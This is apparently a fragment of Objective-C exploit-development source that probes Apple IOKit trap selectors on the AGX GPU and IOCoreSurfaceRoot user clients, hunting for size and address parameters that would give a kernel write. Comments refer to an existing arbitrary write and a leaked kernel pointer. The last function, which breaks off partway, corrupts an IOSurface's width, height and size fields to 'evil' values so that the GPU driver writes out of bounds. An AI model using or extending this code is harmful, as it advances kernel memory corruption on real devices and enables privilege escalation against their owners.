
    int accepted = 0, changed = 0, calls = 0;

    for (int si = 0; si < NS; si++) {
        uint32_t sel = sels[si];
        for (int arity = 3; arity <= 6; arity++) {
            if (!traps[arity]) continue;
            // sweep the LAST argument of this arity, holding the rest at 0, so a
            // change is attributable to that position alone
            kern_return_t prev = 0;
            int first = 1;
            for (int vi = 0; vi < NV; vi++) {
                uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
                a[arity - 1] = (uintptr_t)vals[vi];
                kern_return_t kr = traps[arity](c, sel, a[0], a[1], a[2], a[3],
                                                a[4], a[5]);
                calls++;
                if (first) { prev = kr; first = 0; }
                else if (kr != prev) {
                    changed++;
                    [buf appendFormat:@"  sel=%2u arity=%d arg%d=%llu -> %#x "
                                @"(was %#x)\n", sel, arity, arity - 1,
                     (unsigned long long)vals[vi], kr, prev];
                    prev = kr;
                }
                if (kr == 0) accepted++;
            }
            // and the FIRST argument at this arity, holding the rest at 0
            prev = 0; first = 1;
            for (int vi = 0; vi < NV; vi++) {
                uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
                a[0] = (uintptr_t)vals[vi];
                kern_return_t kr = traps[arity](c, sel, a[0], a[1], a[2], a[3],
                                                a[4], a[5]);
                calls++;
                if (first) { prev = kr; first = 0; }
                else if (kr != prev) {
                    changed++;
                    [buf appendFormat:@"  sel=%2u arity=%d arg0=%llu -> %#x "
                                @"(was %#x)\n", sel, arity,
                     (unsigned long long)vals[vi], kr, prev];
                    prev = kr;
                }
                if (kr == 0) accepted++;
            }
        }
    }
    IOServiceClose(c);

    [buf appendFormat:@"\ntotal: %d calls, %d returned 0, %d code changes\n",
     calls, accepted, changed];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"trap arity sweep done: %d calls, %d returned 0, %d "
                 @"changed, written to %@\n", calls, accepted, changed, logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  sel="] || [line hasPrefix:@"total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- with the sub-operation selected, what do the other arguments do? --------
// The arity sweep found the parsing position moves with the arity, which is the
// signature of a handler that reads a fixed argument INDEX rather than a fixed
// count:
//
//     sel=4, 5, 6   arity 2   arg2 = 2  -> 0xe   (driver-specific status)
//     sel=6         arity 4   arg3 = 2  -> 0xe   (same status, one slot along)
//
// 0xe is not a standard IOKit code, so it is a driver-specific status - and it
// appears for exactly one value of exactly one argument, which is the shape of a
// sub-operation selector.  If that is what it is, the OTHER arguments become the
// parameters for that sub-operation, and they have never been swept with it
// selected.
//
// This fixes the parsing argument at the value that produces 0xe and sweeps every
// other argument across a wide range.  A selector whose answer changes with a
// parameter while the sub-operation is fixed is reading that parameter, and a
// parameter that behaves like a size or an offset is the write path.
NSString *ModTrapParams(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"trap_params.txt"];
    NSMutableString *buf = [NSMutableString string];

    typedef kern_return_t (*TrapN)(io_connect_t, uint32_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
    TrapN traps[7] = {NULL};
    const char *tnames[7] = {"IOConnectTrap0", "IOConnectTrap1", "IOConnectTrap2",
                             "IOConnectTrap3", "IOConnectTrap4", "IOConnectTrap5",
                             "IOConnectTrap6"};
    for (int i = 0; i < 7; i++) traps[i] = (TrapN)dlsym(RTLD_DEFAULT, tnames[i]);

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) { [out appendFormat:@"not openable (kr=%#x)\n", r]; return out; }

    // the (selector, arity, parsing index) triples the previous sweeps found
    struct { uint32_t sel; int arity; int pidx; } shapes[] = {
        {4, 2, 1}, {5, 2, 1}, {6, 2, 1}, {6, 4, 3},
    };
    const int NSH = 4;

    // parameter values: small, page-ish, and the extremes
    const uint64_t vals[] = {
        0, 1, 2, 3, 4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096,
        8192, 16384, 32768, 65536, 0x100000, 0x7fffffff, 0x80000000,
        0xffffffffffffffffULL
    };
    const int NV = (int)(sizeof vals / sizeof vals[0]);

    int changed = 0, calls = 0, opSelected = 0;

    for (int sh = 0; sh < NSH; sh++) {
        uint32_t sel = shapes[sh].sel;
        int arity = shapes[sh].arity;
        int pidx = shapes[sh].pidx;
        if (!traps[arity]) continue;

        [buf appendFormat:@"\n==== sel=%u arity=%d, arg%d = 2 (the 0xe case) ====\n",
         sel, arity, pidx];

        // confirm the sub-operation is selected
        uintptr_t base[6] = {0, 0, 0, 0, 0, 0};
        base[pidx] = 2;
        kern_return_t okr = traps[arity](c, sel, base[0], base[1], base[2],
                                         base[3], base[4], base[5]);
        calls++;
        [buf appendFormat:@"  baseline (arg%d=2): %#x\n", pidx, okr];
        if (okr == (kern_return_t)0xe) opSelected++;

        // sweep every OTHER argument with the sub-operation held
        for (int ai = 0; ai < arity; ai++) {
            if (ai == pidx) continue;
            kern_return_t prev = okr;
            int first = 1;
            for (int vi = 0; vi < NV; vi++) {
                uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
                a[pidx] = 2;
                a[ai] = (uintptr_t)vals[vi];
                kern_return_t kr = traps[arity](c, sel, a[0], a[1], a[2],
                                                a[3], a[4], a[5]);
                calls++;
                if (first) { prev = kr; first = 0; }
                else if (kr != prev) {
                    changed++;
                    [buf appendFormat:@"  arg%d=%llu -> %#x (was %#x)\n", ai,
                     (unsigned long long)vals[vi], kr, prev];
                    prev = kr;
                }
            }
        }
    }
    IOServiceClose(c);

    [buf appendFormat:@"\ntotal: %d calls, %d code changes, %d shapes where the "
                 "0xe sub-operation was confirmed\n",
     calls, changed, opSelected];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"trap params done: %d calls, %d changed, %d sub-ops "
                 @"confirmed, written to %@\n", calls, changed, opSelected, logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  arg"] || [line hasPrefix:@"  baseline"]
            || [line hasPrefix:@"===="] || [line hasPrefix:@"total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- the exact size threshold on the trap path -------------------------------
// With the sub-operation selected, sel=6 at arity 4 has a size parameter:
//
//     arg3 = 2 (the 0xe sub-operation), arg1 swept:
//         arg1 = 0..?    -> 0xe       (the sub-operation is accepted)
//         arg1 = 512     -> 0xe00002c2 (rejected)
//
// That is a size check on a raw 64-bit scalar handed straight to the driver with
// no marshalling, which is the first size comparison found on this path.  A size
// check that can be located can be probed: if the driver accepts N bytes but only
// validates a prefix, or if the check is off by one at the boundary, the boundary
// is the bug.
//
// This walks arg1 one value at a time to find the exact byte where the answer
// changes, then does the same for arg0 and arg2, so all three parameters are
// bounded rather than sampled.
NSString *ModTrapFine(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"trap_fine.txt"];
    NSMutableString *buf = [NSMutableString string];

    typedef kern_return_t (*TrapN)(io_connect_t, uint32_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
    TrapN t4 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap4");
    if (!t4) { [out appendString:@"IOConnectTrap4: ABSENT\n"]; return out; }

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) { [out appendFormat:@"not openable (kr=%#x)\n", r]; return out; }

    // the shape: sel=6, arity 4, arg3 = 2 selects the sub-operation
    const uint32_t SEL = 6;
    const int PIDX = 3;
    int changed = 0, calls = 0;

    for (int ai = 0; ai < 4; ai++) {
        if (ai == PIDX) continue;
        [buf appendFormat:@"\n==== arg%d swept one value at a time, arg%d=2 ====\n",
         ai, PIDX];
        kern_return_t prev = 0;
        int first = 1;
        int changes = 0;
        for (uint64_t v = 0; v <= 1024; v++) {
            uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
            a[PIDX] = 2;
            a[ai] = (uintptr_t)v;
            kern_return_t kr = t4(c, SEL, a[0], a[1], a[2], a[3], a[4], a[5]);
            calls++;
            if (first) { prev = kr; first = 0; }
            else if (kr != prev) {
                changes++;
                changed++;
                [buf appendFormat:@"  arg%d=%llu -> %#x (was %#x)\n", ai,
                 (unsigned long long)v, kr, prev];
                prev = kr;
            }
        }
        [buf appendFormat:@"  arg%d: %d code changes across 0..1024\n", ai, changes];
    }
    IOServiceClose(c);

    [buf appendFormat:@"\ntotal: %d calls, %d code changes\n", calls, changed];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"trap fine sweep done: %d calls, %d changed, written to %@\n",
     calls, changed, logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  arg"] || [line hasPrefix:@"===="]
            || [line hasPrefix:@"total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- the size has a maximum; where is the address it sizes? ------------------
// sel=6 at arity 4 with arg3 = 2 takes a size in arg1 with a maximum of exactly
// 256, and arg0 and arg2 do nothing across 0..1024.  A size with no address is
// useless, so the address is either in a position that small values cannot reach,
// or it is carried differently.
//
// The trap path hands the driver raw 64-bit scalars, so an address would be a
// pointer-like value - the high bits set, the low bits an offset.  The earlier
// sweeps only ever put small integers and the two extremes into arg0, never the
// shapes a real pointer takes.
//
// This holds the sub-operation and a valid size fixed and sweeps arg0 across the
// full 64-bit space in the shapes an address actually takes: the userspace ranges,
// the kernel ranges, page-aligned values, and offsets within them.  A selector
// whose answer changes when arg0 becomes pointer-shaped is reading an address,
// and an address plus a size is the pair a write needs.
NSString *ModTrapAddr(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"trap_addr.txt"];
    NSMutableString *buf = [NSMutableString string];

    typedef kern_return_t (*TrapN)(io_connect_t, uint32_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
    TrapN t4 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap4");
    if (!t4) { [out appendString:@"IOConnectTrap4: ABSENT\n"]; return out; }

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) { [out appendFormat:@"not openable (kr=%#x)\n", r]; return out; }

    // the shapes an address takes
    const uint64_t vals[] = {
        // userspace ranges
        0x100000000ULL, 0x100001000ULL, 0x100002000ULL, 0x100010000ULL,
        0x100100000ULL, 0x104000000ULL, 0x110000000ULL, 0x1a0000000ULL,
        0x1c0000000ULL, 0x200000000ULL, 0x300000000ULL, 0x400000000ULL,
        0x500000000ULL, 0x600000000ULL, 0x700000000ULL,
        // kernel ranges
        0xfffffe0000000000ULL, 0xfffffe1000000000ULL, 0xfffffe2000000000ULL,
        0xfffffff000000000ULL, 0xfffffff00a000000ULL, 0xfffffff00a42fd0cULL,
        0xffffff8000000000ULL, 0xffffff9000000000ULL,
        // page-aligned and offset
        0x1000, 0x2000, 0x4000, 0x10000, 0x100000, 0x1000000,
        // and the previous small sweep, as a control
        0, 1, 64, 256, 257, 512, 1024,
    };
    const int NV = (int)(sizeof vals / sizeof vals[0]);

    int changed = 0, calls = 0;

    // sel=6, arity 4, arg3 = 2 selects the sub-operation, arg1 = 64 is a valid size
    const uint32_t SEL = 6;
    for (int ai = 0; ai < 4; ai++) {
        if (ai == 1 || ai == 3) continue;       // size and sub-op are held
        [buf appendFormat:@"\n==== arg%d swept (arg1=64, arg3=2) ====\n", ai];
        kern_return_t prev = 0;
        int first = 1;
        for (int vi = 0; vi < NV; vi++) {
            uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
            a[1] = 64;
            a[3] = 2;
            a[ai] = (uintptr_t)vals[vi];
            kern_return_t kr = t4(c, SEL, a[0], a[1], a[2], a[3], a[4], a[5]);
            calls++;
            if (first) { prev = kr; first = 0; }
            else if (kr != prev) {
                changed++;
                [buf appendFormat:@"  arg%d=%#llx -> %#x (was %#x)\n", ai,
                 (unsigned long long)vals[vi], kr, prev];
                prev = kr;
            }
        }
    }

    // and the size itself, at every value up to its maximum, with arg0 pointer-shaped
    [buf appendString:@"\n==== arg1 swept with arg0 pointer-shaped ====\n"];
    for (int vi = 0; vi < NV; vi++) {
        kern_return_t prev = 0;
        int first = 1;
        for (uint64_t sz = 0; sz <= 256; sz++) {
            uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
            a[0] = (uintptr_t)vals[vi];
            a[1] = (uintptr_t)sz;
            a[3] = 2;
            kern_return_t kr = t4(c, SEL, a[0], a[1], a[2], a[3], a[4], a[5]);
            calls++;
            if (first) { prev = kr; first = 0; }
            else if (kr != prev) {
                changed++;
                [buf appendFormat:@"  arg0=%#llx arg1=%llu -> %#x (was %#x)\n",
                 (unsigned long long)vals[vi], (unsigned long long)sz, kr, prev];
                prev = kr;
            }
        }
    }
    IOServiceClose(c);

    [buf appendFormat:@"\ntotal: %d calls, %d code changes\n", calls, changed];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"trap addr sweep done: %d calls, %d changed, written to %@\n",
     calls, changed, logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  arg"] || [line hasPrefix:@"===="]
            || [line hasPrefix:@"total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- does a predecessor turn 0xe into 0 on the trap path? --------------------
// sel=6 at arity 4 with arg3 = 2 returns 0xe - a driver-specific status that is
// not a standard IOKit code.  Every other selector at that shape returns either 0
// or a standard refusal, so 0xe is this selector's own "accepted but incomplete"
// answer: the operation was understood and something it needs is not there yet.
//
// If that is what it means, a predecessor can supply the missing thing, and 0xe
// would become 0 - at which point the operation would actually run.  This is the
// sequencing question applied to the trap path, and it has never been asked: the
// sequencing sweep drove selectors through IOConnectCallStructMethod and compared
// return codes, while this surface is reached through IOConnectTrap.
//
// Construction: for each candidate predecessor, a FRESH connection on which that
// selector is driven once through the trap path, then the target shape is called
// and its code compared against the no-predecessor baseline.  A fresh connection
// per predecessor so the state under test is exactly "this one selector ran" -
// the mistake that made the JPEG size-threshold lead unreproducible.
NSString *ModTrapSeq(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"trap_seq.txt"];
    NSMutableString *buf = [NSMutableString string];

    typedef kern_return_t (*TrapN)(io_connect_t, uint32_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
    // Trap2 takes four arguments, not eight: declaring it through the eight-
    // parameter typedef made the call fail with "too few arguments", which is
    // the compiler catching a mismatch the cast would otherwise have hidden.
    typedef kern_return_t (*Trap2Fn)(io_connect_t, uint32_t, uintptr_t, uintptr_t);
    Trap2Fn t2 = (Trap2Fn)dlsym(RTLD_DEFAULT, "IOConnectTrap2");
    TrapN t4 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap4");
    if (!t2 || !t4) { [out appendString:@"trap entry points ABSENT\n"]; return out; }

    // the baseline: the target shape with nothing before it
    io_connect_t c0 = 0;
    int r0 = openUserClient("AGXAcceleratorG13P_B0", 1, &c0);
    if (r0 != 0 || !c0) { [out appendFormat:@"not openable (kr=%#x)\n", r0]; return out; }
    kern_return_t base = t4(c0, 6, 0, 64, 0, 2, 0, 0);
    IOServiceClose(c0);
    [buf appendFormat:@"baseline (sel=6 arity=4 arg1=64 arg3=2, no predecessor): "
                 @"%#x\n", base];
    [out appendFormat:@"baseline: %#x\n", base];

    // predecessor values to try: the ones that produced non-trivial codes
    const uint64_t pvals[] = {0, 1, 2, 3, 4, 8, 0x10, 0x20, 64, 256};
    const int NPV = (int)(sizeof pvals / sizeof pvals[0]);

    int unlocked = 0, calls = 0;
    const uint32_t NPRE = 32;

    for (uint32_t pre = 0; pre < NPRE; pre++) {
        for (int pv = 0; pv < NPV; pv++) {
            io_connect_t c = 0;
            int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
            if (r != 0 || !c) continue;

            // the predecessor, driven once through the trap path
            t2(c, pre, (uintptr_t)pvals[pv], 0);
            calls++;

            // then the target shape
            kern_return_t kr = t4(c, 6, 0, 64, 0, 2, 0, 0);
            calls++;
            if (kr != base) {
                unlocked++;
                NSMutableString *l = [NSMutableString stringWithFormat:
                    @"[tseq] sel=6 after predecessor sel=%u arg=%llu -> %#x "
                    @"(baseline %#x)", [NSString stringWithUTF8String:"AGX"],
                    pre, (unsigned long long)pvals[pv], kr, base];
                [buf appendFormat:@"%@\n", l];
                [out appendFormat:@"%@\n", l];
                AveLog([@"    " stringByAppendingString:l]);
            }
            IOServiceClose(c);
        }
    }
    [buf appendFormat:@"\ntotal: %d calls, %d shapes where the target code "
                 @"changed\n", calls, unlocked];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"trap sequencing done: %d calls, %d changed, written to %@\n",
     calls, unlocked, logf];
    return out;
}

// ---- the trap path on EVERY openable connection, not just the GPU ------------
// The trap drive found 22 accepting selectors on AGXAcceleratorG13P_B0 type=1 and
// characterised them completely: a sub-operation select, a correctly-bounded size,
// no address, no predecessor.  That characterisation is real, but it is a
// characterisation of ONE connection.
//
// IOConnectTrap0..6 are exported and take an io_connect_t, so the path is
// available on every one of the 150 openable connections - and it has only ever
// been driven on the GPU.  The same blind spot that hid the AppleKeyStore selector
// set at types 8..15 and the scalar half of the ABI: measuring one member of a set
// and reporting the set as measured.
//
// This drives the trap path across every openable connection and reports which
// ones have accepting selectors, so the surface is counted rather than assumed.
NSString *ModTrapAll(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"trap_all.txt"];
    NSMutableString *buf = [NSMutableString string];

    typedef kern_return_t (*Trap2Fn)(io_connect_t, uint32_t, uintptr_t, uintptr_t);
    Trap2Fn t2 = (Trap2Fn)dlsym(RTLD_DEFAULT, "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2: ABSENT\n"]; return out; }

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    const uint64_t vals[] = {0, 1, 2, 3, 4, 8, 0x10, 0x20, 0x40, 0x80, 0x100,
                             0x1000, 0x10000, 0x7fffffff, 0x80000000,
                             0xffffffffffffffffULL};
    const int NV = (int)(sizeof vals / sizeof vals[0]);

    int live = 0, calls = 0;
    const uint32_t NS = 32;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        if ((e % 10) == 0)
            AveLog([NSString stringWithFormat:@"    trapall: %d/%d %@",
                   e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        int connAccepts = 0;
        kern_return_t firstCode = 0;
        int firstSel = -1;

        for (uint32_t sel = 0; sel < NS; sel++) {
            for (int vi = 0; vi < NV; vi++) {
                kern_return_t kr = t2(c, sel, (uintptr_t)vals[vi], 0);
                calls++;
                // an accepting selector is one that does not return a standard
                // refusal: the trap path has no argument marshalling, so a
                // selector that does not exist at all answers differently from
                // one that exists and refuses
                if (kr != (kern_return_t)0xe00002c2
                    && kr != (kern_return_t)0xe00002c7) {
                    connAccepts++;
                    if (firstSel < 0) {
                        firstSel = (int)sel;
                        firstCode = kr;
                    }
                }
            }
        }
        if (connAccepts > 0) {
            live++;
            NSMutableString *l = [NSMutableString stringWithFormat:
                @"[trapall] %@ type=%u: %d accepting calls, first sel=%d kr=%#x",
                [NSString stringWithUTF8String:ents[e].name], ents[e].type,
                connAccepts, firstSel, firstCode];
            AveLog([@"    " stringByAppendingString:l]);
            [buf appendFormat:@"%@\n", l];
            [out appendFormat:@"%@\n", l];
        }
        IOServiceClose(c);
    }
    [buf appendFormat:@"\ntotal: %d connections probed, %d calls, %d connections "
                 @"with accepting trap selectors\n", ne, calls, live];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"trap all done: %d connections, %d calls, %d live, "
                 @"written to %@\n", ne, calls, live, logf];
    return out;
}

// ---- IOCoreSurfaceRoot: the connection that both parses and has a kptr -------
// The trap-all sweep found 150 live connections, of which 17 accept everything -
// the signature of a user client with no trap handler, where IOKit's default
// answers for every argument.  Two discriminate, and one of them was already
// characterised: AGXAcceleratorG13P_B0.
//
// The other is IOCoreSurfaceRoot type=0: 336 accepting calls out of 512, first
// accepting selector sel=6, returning kr=0xe00002bf - a code seen nowhere else in
// this campaign.  It matters more than the GPU because the in-process arbitrary
// write already reaches this surface: the IOSurface inner struct was located at
// IOSurfaceRef+0x08, every published field confirmed, and the kernel pointer at
// +0x058 shown stable across runs.  A trap handler that parses on the connection
// whose inner struct already holds a kernel pointer is the most interesting place
// on the device for one to be.
//
// This drives IOCoreSurfaceRoot through every trap arity, every selector, with
// both arguments swept widely, and records every distinct code - so the surface
// is mapped rather than sampled, and a selector whose answer tracks an argument
// is found wherever it is.
NSString *ModIOSRTrap(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"iosr_trap.txt"];
    NSMutableString *buf = [NSMutableString string];

    typedef kern_return_t (*Trap2Fn)(io_connect_t, uint32_t, uintptr_t, uintptr_t);
    typedef kern_return_t (*TrapN)(io_connect_t, uint32_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
    Trap2Fn t2 = (Trap2Fn)dlsym(RTLD_DEFAULT, "IOConnectTrap2");
    TrapN t4 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap4");
    TrapN t6 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap6");
    if (!t2 || !t4 || !t6) { [out appendString:@"trap entry points ABSENT\n"]; return out; }

    io_connect_t c = 0;
    int r = openUserClient("IOCoreSurfaceRoot", 0, &c);
    if (r != 0 || !c) { [out appendFormat:@"not openable (kr=%#x)\n", r]; return out; }
    [buf appendString:@"IOCoreSurfaceRoot type=0: OPEN, driving the trap path\n"];

    // values that bracket every plausible threshold, plus pointer shapes
    const uint64_t vals[] = {
        0, 1, 2, 3, 4, 5, 6, 7, 8, 0x10, 0x20, 0x40, 0x80, 0x100, 0x1000,
        0x10000, 0x7fffffff, 0x80000000, 0xffffffffffffffffULL,
        0x100000000ULL, 0x100001000ULL, 0xfffffe0000000000ULL,
        0xfffffff000000000ULL
    };
    const int NV = (int)(sizeof vals / sizeof vals[0]);

    int changed = 0, calls = 0;
    const uint32_t NS = 32;

    for (uint32_t sel = 0; sel < NS; sel++) {
        // arity 2: arg1 swept, arg2 held at 0
        kern_return_t prev = 0;
        int first = 1;
        for (int vi = 0; vi < NV; vi++) {
            kern_return_t kr = t2(c, sel, (uintptr_t)vals[vi], 0);
            calls++;
            if (first) { prev = kr; first = 0; }
            else if (kr != prev) {
                changed++;
                [buf appendFormat:@"  t2 sel=%2u arg1=%#llx -> %#x (was %#x)\n",
                 sel, (unsigned long long)vals[vi], kr, prev];
                prev = kr;
            }
        }
        // arity 2: arg2 swept, arg1 held at 0
        prev = 0; first = 1;
        for (int vi = 0; vi < NV; vi++) {
            kern_return_t kr = t2(c, sel, 0, (uintptr_t)vals[vi]);
            calls++;
            if (first) { prev = kr; first = 0; }
            else if (kr != prev) {
                changed++;
                [buf appendFormat:@"  t2 sel=%2u arg2=%#llx -> %#x (was %#x)\n",
                 sel, (unsigned long long)vals[vi], kr, prev];
                prev = kr;
            }
        }
        // arity 4: arg3 swept (the position AGX's sub-operation lived in)
        prev = 0; first = 1;
        for (int vi = 0; vi < NV; vi++) {
            uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
            a[3] = (uintptr_t)vals[vi];
            kern_return_t kr = t4(c, sel, a[0], a[1], a[2], a[3], a[4], a[5]);
            calls++;
            if (first) { prev = kr; first = 0; }
            else if (kr != prev) {
                changed++;
                [buf appendFormat:@"  t4 sel=%2u arg3=%#llx -> %#x (was %#x)\n",
                 sel, (unsigned long long)vals[vi], kr, prev];
                prev = kr;
            }
        }
        // arity 6: arg5 swept, the position one past the struct-method fields
        prev = 0; first = 1;
        for (int vi = 0; vi < NV; vi++) {
            uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
            a[5] = (uintptr_t)vals[vi];
            kern_return_t kr = t6(c, sel, a[0], a[1], a[2], a[3], a[4], a[5]);
            calls++;
            if (first) { prev = kr; first = 0; }
            else if (kr != prev) {
                changed++;
                [buf appendFormat:@"  t6 sel=%2u arg5=%#llx -> %#x (was %#x)\n",
                 sel, (unsigned long long)vals[vi], kr, prev];
                prev = kr;
            }
        }
    }
    IOServiceClose(c);

    [buf appendFormat:@"\ntotal: %d calls, %d code changes\n", calls, changed];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"IOCoreSurfaceRoot trap drive done: %d calls, %d changed, "
                 @"written to %@\n", calls, changed, logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  t"] || [line hasPrefix:@"total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- hand the GPU a surface whose geometry we control ------------------------
// Two things have been measured separately and never together:
//
//   IOSurface geometry    the inner struct at IOSurfaceRef+0x08 lives in OUR heap,
//                         the magics confirm it, and overwriting width at +0x098,
//                         height at +0xa0, allocSize at +0x090 or bytesPerRow at
//                         +0xa8 makes IOSurfaceGetWidth/Height/AllocSize/
//                         BytesPerRow return exactly the value written.  A field the
//                         kernel trusts is ours to set.
//
//   the AGX trap path     22 selectors accept raw 64-bit scalars with no
//                         marshalling, and a surface ID is a scalar.
//
// Put together: corrupt a surface's geometry, then hand its ID to the GPU driver.
// A driver that computes an offset from width or bytesPerRow will compute it from
// OUR value, and a surface whose declared extent exceeds its real allocation turns
// a normal GPU write into an out-of-bounds one.
//
// Every call is announced first, so a hang or a crash names the selector rather
// than the run.
NSString *ModIOSRtoAGX(void) {
    NSMutableString *out = [NSMutableString string];

    // ---- build a surface and confirm we can write its geometry ----
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(64), (id)kIOSurfaceHeight: @(64),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }

    uint64_t obj = (uint64_t)surf;
    uint64_t inner = *(uint64_t *)(obj + 0x08);
    if (inner < 0x100000000ULL || inner > 0x7f0000000000ULL) {
        [out appendFormat:@"bad inner pointer %#llx\n",
         (unsigned long long)inner];
        CFRelease(surf); return out;
    }
    uint64_t *t = (uint64_t *)inner;
    uint64_t m1 = t[0x28 / 8], m2 = t[0x60 / 8];
    if (m1 != 0x4d55545aULL || m2 != 0x4d55545a4d55545aULL) {
        [out appendString:@"magic mismatch - not the inner struct\n"];
        CFRelease(surf); return out;
    }
    uint32_t surfID = IOSurfaceGetID(surf);
    [out appendFormat:@"surface %u: inner=%#llx, real w=%lu h=%lu bpr=%zu "
                 @"alloc=%zu\n", surfID, (unsigned long long)inner,
     (unsigned long)IOSurfaceGetWidth(surf),
     (unsigned long)IOSurfaceGetHeight(surf),
     IOSurfaceGetBytesPerRow(surf), IOSurfaceGetAllocSize(surf)];

    // ---- corrupt the geometry to values far beyond the real allocation ----
    // the allocation is 64x64x4 = 16384 bytes; a driver that trusts these fields
    // will compute offsets up to the corrupted extent
    uint64_t evilW = 0x10000;      // 65536
    uint64_t evilH = 0x10000;
    uint64_t evilBpr = 0x40000;    // 262144
    uint64_t evilAlloc = 0x100000; // 1048576
    t[0x98 / 8] = evilW;
    t[0xa0 / 8] = evilH;
